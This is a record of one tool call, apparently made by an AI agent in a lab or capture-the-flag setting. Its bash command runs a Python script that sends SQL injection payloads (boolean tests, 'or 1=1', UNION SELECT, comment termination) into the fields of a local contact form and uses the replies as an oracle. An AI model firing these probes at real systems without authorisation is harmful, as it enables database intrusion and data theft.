# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0,1","command":"python3 - \u003c\u003c'PY'\nimport http.client, urllib.parse, time\n\ndef post(fields):\n    body=urllib.parse.urlencode(fields)\n    conn=http.client.HTTPConnection('127.0.0.1',32867,timeout=10)\n    conn.request('POST','/send.php',body,{'Content-Type':'application/x-www-form-urlencoded'})\n    r=conn.getresponse()\n    b=r.read().decode(errors='replace')\n    conn.close()\n    return ('Contact sent successfully' in b), r.status\n\nbase={'email':'a@b.com','fullname':'test','phone':'123','subject':'t'}\nprint('base', post(base))\ntests=[\n ('fullname', \"test' and 1=1-- \"),\n ('fullname', \"test' and 1=2-- \"),\n ('fullname', \"test' or 1=1-- \"),\n ('fullname', \"test'-- \"),\n ('fullname', \"test' UNION SELECT 1,2,3-- \"),\n ('subject', \"t' and 1=1-- \"),\n ('subject', \"t' and 1=2-- \"),\n ('email', \"a'@b.com'-- \"),\n ('phone', \"123'-- \"),\n ('fullname', \"test' and (SELECT 1)=1-- \"),\n]\nfor f,p in tests:\n    d=dict(base); d[f]=p\n    print(f, repr(p), post(d))\nPY"},"identifier":"httpclient_oracle_matrix"}
```

